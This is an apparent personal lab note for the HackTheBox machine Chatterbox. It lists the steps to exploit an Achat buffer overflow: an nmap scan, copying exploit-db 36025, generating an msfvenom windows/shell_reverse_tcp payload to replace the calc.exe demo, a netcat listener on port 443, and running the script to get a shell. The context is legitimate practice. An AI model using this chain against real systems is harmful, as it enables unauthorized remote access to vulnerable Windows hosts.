On machine chatterbox on HackTheBox

Achat Exploit - [https://www.exploit-db.com/exploits/36025](https://www.exploit-db.com/exploits/36025)

Achat Exploit (Metasploit) - [https://www.rapid7.com/db/modules/exploit/windows/misc/achat_bof](https://www.rapid7.com/db/modules/exploit/windows/misc/achat_bof)

- nmap -T4 -A -p- ip
- ![[Pasted image 20250430082558.png]]
- searchsploit achat
- cp /usr/share/exploitdb/exploits/windows/remote/36025.py 3.py
- nano 3.py
- it is a buffer overflow exploit python file
- change the command
- it is opening a calc.exe(calculator) but we dont want that. we want to open reverse shell
- change to following windows/exec>>>>
- windows/shell_reverse_tcp LHOST=ip LPORT=443
- copy that command
- new tab 
- paste that command
- it is a msfvenom command
- copy the response and paste it in 3.py
- change udp address
- new ab
- nc -nvlp 443
- python 3.py
- whoami
